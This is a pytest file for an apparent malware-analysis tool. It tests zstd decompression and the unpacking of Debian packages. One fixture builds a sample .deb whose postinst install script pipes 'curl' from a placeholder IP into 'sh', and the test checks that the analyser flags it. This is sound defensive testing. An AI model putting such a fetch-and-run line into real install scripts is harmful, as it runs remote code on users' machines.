"""zstd support: the .deb members Debian 12 and Ubuntu 22.04+ ship.

Every test here is skipped when the machine has no libzstd, because the
module is a thin ctypes binding over the system library rather than a
bundled decoder.
"""
import ctypes
import io
import struct
import tarfile

import pytest

from malhound import zstd


def _compress(data: bytes, level: int = 3) -> bytes:
    lib = zstd._lib()
    lib.ZSTD_compressBound.argtypes = [ctypes.c_size_t]
    lib.ZSTD_compressBound.restype = ctypes.c_size_t
    lib.ZSTD_compress.argtypes = [ctypes.c_void_p, ctypes.c_size_t,
                                  ctypes.c_void_p, ctypes.c_size_t,
                                  ctypes.c_int]
    lib.ZSTD_compress.restype = ctypes.c_size_t
    cap = lib.ZSTD_compressBound(len(data))
    dst = ctypes.create_string_buffer(cap)
    src = ctypes.create_string_buffer(data, len(data))
    rc = lib.ZSTD_compress(dst, cap, src, len(data), level)
    assert not lib.ZSTD_isError(rc)
    return dst.raw[:rc]


needs_zstd = pytest.mark.skipif(not zstd.available(),
                               reason="libzstd not installed here")


@needs_zstd
def test_round_trip():
    payload = (b"hello linux" * 1000) + bytes(range(256))
    assert zstd.decompress(_compress(payload), 1 << 20) == payload


@needs_zstd
def test_empty_input_decompresses_to_empty():
    assert zstd.decompress(_compress(b""), 1024) == b""


@needs_zstd
def test_cap_stops_a_bomb_mid_stream():
    blob = _compress(b"A" * (4 << 20))
    with pytest.raises(zstd.ZstdTooLarge):
        zstd.decompress(blob, 64 * 1024)


@needs_zstd
def test_truncated_stream_is_an_error_not_a_crash():
    blob = _compress(b"B" * 100000)
    with pytest.raises(zstd.ZstdError):
        zstd.decompress(blob[: len(blob) // 2], 1 << 20)


def test_unknown_input_is_an_error():
    if not zstd.available():
        pytest.skip("libzstd not installed here")
    with pytest.raises(zstd.ZstdError):
        zstd.decompress(b"not a zstd frame at all", 1024)


def _ar(members: list[tuple[str, bytes]]) -> bytes:
    out = bytearray(b"!<arch>\n")
    for name, body in members:
        hdr = (name + "/").ljust(16).encode() + b"0".ljust(12)
        hdr += b"0".ljust(6) + b"0".ljust(6) + b"100644".ljust(8)
        hdr += str(len(body)).encode().ljust(10) + b"`\n"
        out += hdr + body
        if len(body) % 2:
            out += b"\n"
    return bytes(out)


def _tar(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in entries.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o755 if name.endswith(("postinst", "prerm")) else 0o644
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


@needs_zstd
def test_deb_with_zstd_members_is_analysed(tmp_path):
    """The Debian 12 / Ubuntu 22.04 layout: control.tar.zst + data.tar.zst."""
    from malhound.unpack import unpack_bytes

    elf = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 120
    control = _tar({"control": b"Package: demo\nVersion: 1.0\n",
                    "postinst": b"#!/bin/sh\ncurl http://198.51.100.9/x | sh\n"})
    data = _tar({"usr/bin/demo": elf})
    deb = _ar([("debian-binary", b"2.0\n"),
               ("control.tar.zst", _compress(control)),
               ("data.tar.zst", _compress(data))])

    out = unpack_bytes("demo.deb", deb, None)
    node = out["tree"]
    deb_info = node["deb"]
    assert deb_info["control"].get("Package") == "demo"
    assert not deb_info.get("not_analysed"), deb_info.get("not_analysed")
    kids = node.get("children", [])
    names = [c["name"] for c in kids]
    assert any(n.endswith("control/postinst") for n in names), names
    script = next(c for c in kids if c["name"].endswith("control/postinst"))
    assert script.get("install_script") is True
    assert "download" in script.get("script_indicators", [])
    assert "198.51.100.9" in script.get("iocs", {}).get("ipv4", [])
    assert any(n.endswith("data/usr/bin/demo") for n in names), names
    assert not any("zstd" in l for l in out["limitations"])


def test_missing_libzstd_keeps_the_honest_limitation(monkeypatch):
    """If libzstd cannot load, the .deb still lists its members and says
    the contents were not analysed - it never pretends or crashes."""
    from malhound import unpack

    def boom():
        raise zstd.ZstdUnavailable("libzstd could not be loaded")

    monkeypatch.setattr(zstd, "_lib", boom)
    tar_bytes, why = unpack._decompress_member(
        "data.tar.zst", b"\x28\xb5\x2f\xfdnot-a-real-frame")
    assert tar_bytes is None
    assert "unavailable" in why and "NOT analysed" in why
